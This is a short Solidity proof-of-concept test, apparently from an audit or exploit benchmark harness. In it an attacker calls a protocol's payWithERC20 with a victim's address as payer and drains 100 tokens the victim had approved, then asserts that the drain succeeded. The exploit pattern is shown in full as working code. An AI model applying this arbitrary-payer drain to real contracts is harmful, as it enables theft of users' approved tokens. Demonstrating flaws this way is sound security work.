// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_580_L03_r1 is ExhibitHarness {
    address internal victim;
    address internal attacker;

    function _setup() private {
        victim = address(0xBEEF);
        attacker = address(0xA77AC);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _setup();
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        uint256 before = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - before, 100e18, "attacker did not drain victim");
    }
}
